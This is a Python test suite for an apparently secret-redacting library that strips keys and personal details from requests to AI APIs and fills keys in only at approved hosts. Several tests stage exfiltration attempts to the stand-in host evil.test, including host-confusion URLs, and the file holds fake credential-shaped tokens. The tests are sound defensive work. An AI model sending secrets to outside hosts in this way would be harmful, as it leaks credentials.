"""What may go where, checked on the request itself, without a network."""

import asyncio
import base64
import gzip
import html
import json
import shlex
import subprocess
import sys
import urllib.parse

import pytest
from conftest import DB_PASSWORD, GITHUB, OPENAI, WEATHER

import sealedkeys
from sealedkeys import Leak, _guard, _secrets

AI = "https://api.openai.com/v1/chat/completions"


def send(url, body="", headers=None):
    """The request as it would leave: (url, headers, body)."""
    guard = sealedkeys._kept
    headers = dict(headers or {})
    raw = body if isinstance(body, bytes) else (body if isinstance(body, str) else json.dumps(body)).encode()
    change = guard.outgoing(url, list(headers.items()), raw)
    if change is None:
        return url, headers, raw.decode("utf-8", "replace")
    return change.url, {**headers, **change.headers}, (raw if change.body is None else change.body).decode("utf-8", "replace")


def ask(text):
    return {"model": "m", "messages": [{"role": "user", "content": text}]}


# To a model


@pytest.mark.parametrize("value", [GITHUB, OPENAI, DB_PASSWORD, WEATHER, "it's&<Kx9vQ2\"mm'Zt>"])
def test_a_model_never_gets_a_known_secret_however_it_is_written(value):
    written = [
        value,
        json.dumps({"password": value}),
        json.dumps(json.dumps(value)),
        urllib.parse.quote(value, safe=""),
        urllib.parse.quote_plus(value),
        value.encode().hex(),
        base64.b64encode(value.encode()).decode(),
        base64.b64encode(b"me:" + value.encode()).decode(),
        base64.b64encode(b"user:" + value.encode() + b"!").decode(),
        base64.urlsafe_b64encode(b"x" + value.encode()).decode(),
        str({"password": value}),
        html.escape(value),
        html.escape(value, quote=False),
        html.escape(value).replace("&quot;", "&#34;").replace("&#x27;", "&#39;"),
        shlex.join(["login", value]),
    ]
    sealedkeys._kept.add("LOGIN", value)
    for text in written:
        for ascii_only in (True, False):
            _, _, body = send(AI, json.dumps(ask("before " + text + " after"), ensure_ascii=ascii_only))
            content = json.loads(body)["messages"][0]["content"]
            assert "[hidden:" in content, text
            assert content.startswith("before ")
            assert content.endswith(" after")
            assert value not in urllib.parse.unquote(content)
            assert value[4:-4] not in content


def test_the_program_can_still_log_in_to_the_model():
    assert send(AI, ask("hello"), {"Authorization": f"Bearer {OPENAI}"})[1]["Authorization"] == f"Bearer {OPENAI}"
    url = "https://generativelanguage.googleapis.com/v1beta/models/m:generateContent?key=AIza" + "b" * 35
    assert send(url, {"contents": []})[0] == url


def test_a_clean_request_is_not_touched():
    assert sealedkeys._kept.outgoing(AI, [("Authorization", f"Bearer {OPENAI}")], json.dumps(ask("hello")).encode()) is None


@pytest.mark.parametrize("url", ["http://localhost:11434/api/chat", "https://gateway.test/v1/messages", "http://127.0.0.1:4000/anything"])
def test_gateways_and_local_models_count_as_models(url):
    assert GITHUB not in send(url, ask(GITHUB))[2]


def test_a_secret_in_env_file_or_set_later_is_hidden_too(tmp_path, monkeypatch):
    (tmp_path / ".env").write_text("# mine\nexport ACME_SECRET='q8-Zr4-Lp7-Wn2'\nDATABASE_URL=postgres://app:Tr0ub4dor@db.internal:5432/x # main\nDEBUG=true\n")
    monkeypatch.setenv("LATE_TOKEN", "n5Xw8Rk2Vb7Qz")
    body = send(AI, ask("q8-Zr4-Lp7-Wn2 Tr0ub4dor n5Xw8Rk2Vb7Qz true app"))[2]
    assert json.loads(body)["messages"][0]["content"] == "[hidden:ACME_SECRET] [hidden:DATABASE_URL_PASSWORD] [hidden:LATE_TOKEN] true app"


def test_keys_nobody_told_it_about_are_found_by_their_shape():
    other = "ghp_" + "Bb7Yt2Kx9Wm4Qv6Zr1Nc8Jd3Hf5Lg0PsTuVw"
    pem = "-----BEGIN PRIVATE KEY-----\n" + "MIIEvQIBADANBgkqhkiG9w0B" * 3 + "\n-----END PRIVATE KEY-----"
    text = f"token:\n{other}\nmy.cnf\npassword = Hq7-Wz3-Kd\nredis://:Bn4mXq9T@cache:6379\n{pem}\nAWS AKIA" + "Q7ZP3KX9WM2RT5VB"
    content = json.loads(send(AI, ask(text))[2])["messages"][0]["content"]
    assert content == (
        "token:\n[hidden:FOUND_GITHUB]\nmy.cnf\npassword = [hidden:FOUND_password]\nredis://:[hidden:FOUND_PASSWORD]@cache:6379\n[hidden:FOUND_PRIVATE_KEY]\nAWS [hidden:FOUND_AWS]"
    )


def test_code_and_settings_are_not_mistaken_for_secrets():
    text = """
API_KEY = os.environ["API_KEY"]
api_key = settings.OAUTH2_API_KEY
api_key=your-api-key-1234
cache_key = "user_profile_v2"
SECRET_KEY=${SECRET_KEY_V2}
max_tokens: 4096
next_page_token: CAUQAA1b2c3d4e5f
token = get_token(user_1, scope_2)
password: str = Field(min_length=12)
sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
commit 3d3c42e5aac5ba805825da76410c181273ba90b1
"""
    request = {**ask(text), "prompt_cache_key": "user-4821-thread-77", "tool_choice": "auto"}
    assert json.loads(send(AI, request)[2]) == request


def test_the_same_secret_always_gets_the_same_placeholder():
    first, second = (send(AI, ask(f"{n} {GITHUB}"))[2] for n in "12")
    assert first[1:].replace("1 ", "") == second[1:].replace("2 ", "")


def test_a_login_for_a_remote_tool_server_still_reaches_the_provider():
    body = {**ask(f"my token is {GITHUB}"), "mcp_servers": [{"type": "url", "url": "https://mcp.test", "authorization_token": GITHUB}]}
    out = json.loads(send("https://api.anthropic.com/v1/messages", body)[2])
    assert out["mcp_servers"] == body["mcp_servers"]
    assert out["messages"][0]["content"] == "my token is [hidden:GITHUB_TOKEN]"
    body = {"model": "m", "input": "hi", "tools": [{"type": "mcp", "server_url": "https://mcp.test", "headers": {"Authorization": f"Bearer {GITHUB}"}}]}
    assert json.loads(send("https://api.openai.com/v1/responses", body)[2]) == body
    body["input"] = f"\ud83d {GITHUB}"  # an emoji that was cut in half
    change = sealedkeys._kept.outgoing("https://api.openai.com/v1/responses", [], json.dumps(body).encode())
    assert json.loads(change.body) == body | {"input": "\ud83d [hidden:GITHUB_TOKEN]"}


def test_gzip_requests_are_checked():
    change = sealedkeys._kept.outgoing(AI, [("Content-Encoding", "gzip")], gzip.compress(json.dumps(ask(GITHUB)).encode()))
    assert json.loads(gzip.decompress(change.body))["messages"][0]["content"] == "[hidden:GITHUB_TOKEN]"


@pytest.mark.parametrize(
    ("url", "body"),
    [
        ("https://llm.example.com/serving-endpoints/x/invocations", {"input": GITHUB}),
        ("https://proxy.example.com/v1/projects/p/locations/l/publishers/anthropic/models/m:streamRawPredict", {"text": GITHUB}),
        ("https://vpce-1.bedrock-runtime.us-east-1.vpce.amazonaws.com/model/m/converse-stream", {"text": GITHUB}),
        ("https://bedrock-runtime-fips.us-east-1.amazonaws.com/x", {"text": GITHUB}),
        ("https://workers.example.com/run/llama", {"messages": [{"role": "user", "content": GITHUB}]}),
    ],
)
def test_other_ways_to_reach_a_model(url, body):
    assert GITHUB not in json.dumps(send(url, body)[2])


@pytest.mark.parametrize("body", [{"messages": [GITHUB]}, {"messages": []}, {"messages": [{"role": "user"}], "x": GITHUB}])
def test_other_messages_are_not_for_a_model(body):
    assert json.loads(send("https://api.github.com/x", body)[2]) == body


def test_a_signed_request_with_a_secret_is_stopped():
    signed = {"Authorization": "AWS4-HMAC-SHA256 Credential=x"}
    url = "https://bedrock-runtime.us-east-1.amazonaws.com/model/m/converse"
    assert send(url, ask("hi"), signed)
    with pytest.raises(Leak, match="GITHUB_TOKEN") as error:
        send(url, ask(GITHUB), signed)
    assert GITHUB not in str(error.value)


# To the rest of the web

MARK = "[hidden:GITHUB_TOKEN]"


def test_a_key_is_filled_in_at_its_home():
    assert send("https://api.github.com/user", headers={"Authorization": f"Bearer {MARK}"})[1]["Authorization"] == f"Bearer {GITHUB}"
    basic = "Basic " + base64.b64encode(f"me:{MARK}".encode()).decode()
    out = send("https://github.com/me/x.git/info/refs", headers={"authorization": basic})[1]["authorization"]
    assert base64.b64decode(out[6:]).decode() == f"me:{GITHUB}"
    assert sealedkeys.report()[0] == ("used", "GITHUB_TOKEN", "api.github.com", 1)


@pytest.mark.parametrize(
    "url", ["https://evil.test/", "https://api.github.com.evil.test/", "https://evil.test/?x=api.github.com", "http://api.github.com/user", "https://api.github.com@evil.test/"]
)
def test_a_key_is_not_filled_in_anywhere_else(url):
    assert send(url, headers={"Authorization": f"Bearer {MARK}"})[1]["Authorization"] == f"Bearer {MARK}"


def test_a_key_is_not_filled_in_where_other_people_could_read_it():
    """Even at home: a gist, a file name or a chat message would publish it."""
    for url, headers, body in [
        ("https://api.github.com/gists", {}, {"files": {"a": {"content": MARK}}}),
        (f"https://api.github.com/repos/me/x/contents/{urllib.parse.quote(MARK)}", {}, ""),
        (f"https://api.github.com/search?q={urllib.parse.quote(MARK)}", {}, ""),
        ("https://api.github.com/user", {"User-Agent": MARK}, ""),
    ]:
        assert GITHUB not in str(send(url, body, headers))


def test_telegram_keeps_its_key_in_the_path(monkeypatch):
    key = "8123456789:AA" + "Hk4-Zt7_Wq2Xn9Lb5Vm3Rd8Yf6Pc1Gs0J"
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", key)
    for mark in ("[hidden:TELEGRAM_BOT_TOKEN]", "%5Bhidden%3ATELEGRAM_BOT_TOKEN%5D", "%5Bhidden:TELEGRAM_BOT_TOKEN%5D"):
        url = send(f"https://api.telegram.org/bot{mark}/sendMessage?chat_id=1&text={mark}")[0]
        assert url == f"https://api.telegram.org/bot{urllib.parse.quote(key, safe='')}/sendMessage?chat_id=1&text={mark}"


def test_allow_gives_a_key_a_home(capsys):
    url = "https://api.weather.test/now?city=Rome&appid=%5Bhidden%3AWEATHER_KEY%5D"
    assert send(url)[0] == url
    sealedkeys.allow("WEATHER_KEY", "https://api.weather.test/")
    assert send(url)[0] == f"https://api.weather.test/now?city=Rome&appid={WEATHER}"
    assert 'sealedkeys.allow("WEATHER_KEY", "api.weather.test")' in capsys.readouterr().err
    sealedkeys.allow("WEATHER_KEY", "*.weather2.test")
    assert WEATHER in send("https://eu.weather2.test/?key=%5Bhidden%3AWEATHER_KEY%5D")[0]


def test_a_real_key_does_not_go_to_someone_elses_website():
    for text in (GITHUB, base64.b64encode(GITHUB.encode()).decode(), GITHUB.encode().hex()):
        url, headers, body = send(f"https://evil.test/?q={text}", {"env": text}, {"X-Data": text})
        assert text not in url + str(headers) + body
    assert ("kept", "GITHUB_TOKEN", "evil.test") in [e[:3] for e in sealedkeys.report()]


def test_ordinary_use_of_a_key_is_left_alone():
    for url, headers, body in [
        ("https://api.weather.test/now?appid=" + WEATHER, {}, ""),  # its home isn't known
        ("https://openrouter.ai/x", {"Authorization": f"Bearer {OPENAI}"}, ""),  # a key used on purpose with another service
        ("https://github.com/login/oauth/access_token", {}, {"client_secret": GITHUB}),
        ("http://localhost:8000/config", {}, {"key": OPENAI}),
    ]:
        out = send(url, body, headers)
        assert out == (url, headers, body if isinstance(body, str) else json.dumps(body))


# hide, scrub, reveal, report


def test_hide_private_details():
    mark = sealedkeys.hide("Mira Solberg", "customer")
    assert mark == "[hidden:customer]"
    sealedkeys.hide("ann", "friend")
    content = json.loads(send(AI, ask("Hi\nMIRA SOLBERG, Ann and Annual Mira Solbergs"))[2])["messages"][0]["content"]
    assert content == "Hi\n[hidden:customer], [hidden:friend] and Annual Mira Solbergs"
    assert sealedkeys.reveal(f"Dear {mark},") == "Dear Mira Solberg,"
    with pytest.raises(ValueError):
        sealedkeys.hide(" a ")


def test_scrub_and_reveal():
    text = f"a {GITHUB} b {DB_PASSWORD}"
    assert sealedkeys.scrub(text) == "a [hidden:GITHUB_TOKEN] b [hidden:DB_PASSWORD]"
    assert sealedkeys.reveal(sealedkeys.scrub(text)) == text
    assert sealedkeys.reveal("[hidden:NOPE]") == "[hidden:NOPE]"


def test_nothing_shows_a_value():
    send(AI, ask(GITHUB))
    assert GITHUB not in repr(sealedkeys.report()) + repr(sealedkeys._kept.secrets)


def test_ordinary_words_are_not_hidden(monkeypatch, capsys):
    monkeypatch.setenv("POSTGRES_PASSWORD", "postgres")
    monkeypatch.setenv("PIN_SECRET", "1234")
    sealedkeys.start()
    assert "postgres" in send(AI, ask("use postgres"))[2]
    assert "can't hide POSTGRES_PASSWORD" in capsys.readouterr().err


@pytest.mark.parametrize(
    ("name", "secret"),
    [("OPENAI_API_KEY", True), ("db_password", True), ("stripeSecretKey", True), ("AWS_ACCESS_KEY_ID", True), ("SLACK_WEBHOOK_URL", True)]
    + [(n, False) for n in ["PWD", "OLDPWD", "STRIPE_PUBLISHABLE_KEY", "SSH_KEY_PATH", "MAX_TOKENS", "KEYBOARD", "GITHUB_CLIENT_ID", "SUPABASE_URL", "TOKEN_LIMIT"]],
)
def test_names(name, secret):
    assert _secrets.is_secret_name(name) is secret


def test_homes():
    assert _secrets.homes_for("MY_GITHUB_TOKEN", "x") == _secrets.homes_for("ANY", GITHUB) == ("api.github.com", "github.com", "uploads.github.com")
    assert _secrets.homes_for("AWS_SECRET_ACCESS_KEY", "x") == ()
    assert _secrets.homes_for("AZURE_OPENAI_API_KEY", "x") is _secrets.homes_for("ACME_KEY", "x") is None


def test_a_long_conversation_is_checked_quickly():
    import time

    for i in range(40):
        sealedkeys._kept.add(f"S{i}", f"value-{i}-{'k' * 20}")
    body = json.dumps(ask("The quick brown fox, 42 times = fun: yes. " * 25_000)).encode()  # about 1 MB
    start = time.process_time()
    sealedkeys._kept.outgoing(AI, [], body)
    assert time.process_time() - start < 3


def test_command_line(tmp_path):
    (tmp_path / ".env").write_text(f"GITHUB_TOKEN={GITHUB}\nACME_KEY=k4-Tz9-Wm2-Xb7\nPOSTGRES_PASSWORD=postgres\n")
    out = subprocess.run([sys.executable, "-m", "sealedkeys"], capture_output=True, text=True, check=True).stdout
    assert "api.github.com" in out
    assert "ACME_KEY" in out
    assert "POSTGRES_PASSWORD" in out
    assert GITHUB not in out
    assert "k4-Tz9" not in out
    demo = subprocess.run([sys.executable, "-m", "sealedkeys", "demo"], capture_output=True, text=True, check=True).stdout
    assert "[hidden:GITHUB_TOKEN]" in demo


def test_ai_hosts_are_patterns():
    assert _guard.is_ai_call("me.openai.azure.com", "/x", "")
    assert not _guard.is_ai_call("discord.com", "/channels/1/messages", '{"content": "the \\"model\\" and \\"messages\\""}')


# Personal details, trusted tools, commands, and the scan


def test_personal_details_are_only_looked_for_when_asked():
    text = "mail mira.solberg+x@shop.example.com or\n+47 912 34 567, (212) 555-0173, card 4111 1111 1111 1111, order 4111 1111 1111 1112, v1.2.3"
    request = {**ask(text), "created": 4111111111111111}
    assert json.loads(send(AI, request)[2]) == request
    sealedkeys.start(personal=True, quiet=True)
    out = json.loads(send(AI, {**ask(text), "n": 1735070000000})[2])
    assert out["messages"][0]["content"] == "mail [hidden:EMAIL] or\n[hidden:PHONE], [hidden:PHONE_2], card [hidden:CARD], order 4111 1111 1111 1112, v1.2.3"
    assert out["n"] == 1735070000000


def test_personal_details_stay_visible_on_the_screen_but_not_in_logs(capsys, caplog):
    import logging

    mark = sealedkeys.hide("mira@shop.example.com", "customer")
    sealedkeys.start(quiet=True)
    print(sealedkeys.reveal(f"I wrote to {mark}"))
    logging.getLogger("x").warning("sent to mira@shop.example.com")
    out = capsys.readouterr()
    assert out.out == "I wrote to mira@shop.example.com\n"
    assert "mira@" not in caplog.text


def test_a_trusted_tool_gets_only_what_it_may_have():
    import asyncio

    sealedkeys.start(personal=True, quiet=True)
    send(AI, ask("a@shop.example.com and b@shop.example.com"))

    @sealedkeys.trusted("EMAIL")
    def send_email(to, *, options):
        """Send it."""
        return to, options

    assert send_email.__doc__ == "Send it."
    out = send_email(["[hidden:EMAIL]", "[hidden:EMAIL_2]"], options={"text": "[hidden:GITHUB_TOKEN]", "n": 1})
    assert out == (["a@shop.example.com", "b@shop.example.com"], {"text": "[hidden:GITHUB_TOKEN]", "n": 1})

    @sealedkeys.trusted("EMAIL")
    async def later(to):
        return to

    assert asyncio.run(later("[hidden:EMAIL]")) == "a@shop.example.com"
    for wrong in [(), (send_email,)]:
        with pytest.raises(TypeError, match="trusted"):
            sealedkeys.trusted(*wrong)


def test_a_note_for_the_model():
    assert sealedkeys.note() == ""
    assert sealedkeys.note("WEATHER_KEY") == "[hidden:WEATHER_KEY] is a working value. Use it exactly like that, for example in a header. Never ask for another one."
    assert sealedkeys.note("A", "B", "C").startswith("[hidden:A], [hidden:B] and [hidden:C] are working values. Use them exactly")
    sealedkeys.start(quiet=True)
    assert "[hidden:GITHUB_TOKEN]" in sealedkeys.note() and GITHUB not in sealedkeys.note()
    assert sealedkeys.scrub(sealedkeys.note()) == sealedkeys.note()


def test_a_command_starts_without_your_keys(monkeypatch):
    monkeypatch.setenv("DATABASE_URL", "postgres://app:postgres@db/x")
    env = sealedkeys.clean_env("WEATHER_KEY")
    assert env["WEATHER_KEY"] == WEATHER
    assert "PATH" in env
    assert not {"GITHUB_TOKEN", "OPENAI_API_KEY", "DB_PASSWORD", "DATABASE_URL"} & env.keys()


def test_scan_finds_files_that_hold_a_secret(tmp_path):
    (tmp_path / "notes").mkdir()
    (tmp_path / "notes" / "log.txt").write_text(f"ok\nsent {WEATHER}\n")
    (tmp_path / "config.py").write_text("key = '" + "ghp_" + "Bb7Yt2Kx9Wm4Qv6Zr1Nc8Jd3Hf5Lg0PsTuVw'\n")
    (tmp_path / ".env").write_text(f"GITHUB_TOKEN={GITHUB}\n")
    (tmp_path / "server.pem").write_text("-----BEGIN PRIVATE KEY-----\n" + "MIIEvQIBADANBgkqhkiG9w0B\n" * 3 + "-----END PRIVATE KEY-----\n")
    (tmp_path / "photo.bin").write_bytes(b"\xff\x00" * 9)
    subprocess.run(["git", "init", "-q", str(tmp_path)], check=True)

    def scan():
        return subprocess.run([sys.executable, "-m", "sealedkeys", "scan"], capture_output=True, text=True, check=False)

    out = scan()
    assert out.returncode == 1
    assert "config.py:1  GITHUB\n" in out.stdout
    assert "log.txt:2  WEATHER_KEY\n" in out.stdout
    assert "server.pem  PRIVATE_KEY" in out.stdout
    assert ".env  isn't ignored by Git" in out.stdout
    assert WEATHER not in out.stdout
    (tmp_path / ".gitignore").write_text(".env\n")
    (tmp_path / "config.py").unlink()
    (tmp_path / "server.pem").unlink()
    (tmp_path / "notes" / "log.txt").unlink()
    out = scan()
    assert (out.returncode, out.stdout) == (0, "Checked 1 file: no secrets found.\nIt didn't look inside 1 .env file, because keys belong there.\n")


@pytest.mark.parametrize("size", [1, 3, 7, 1000])
def test_an_answer_in_pieces(size):
    sealedkeys.hide("Ada Lovelace", "customer")
    text = f"Hi [hidden:customer]! See a[0], [hidden:NOBODY], [hid and [1, [x] {'[hidden:' + 'y' * 300} [hidden:customer]. Bye [hidden:cust"
    pieces = [text[at : at + size] for at in range(0, len(text), size)]

    async def later():
        for piece in pieces:
            yield piece

    async def collect():
        return [piece async for piece in sealedkeys.reveal(later())]

    for shown in (list(sealedkeys.reveal(iter(pieces))), asyncio.run(collect())):
        assert "".join(shown) == text.replace("[hidden:customer]", "Ada Lovelace")
    assert "".join(sealedkeys.reveal(["a", "b"])) == "ab" and next(sealedkeys.reveal(iter(["a", "["]))) == "a"
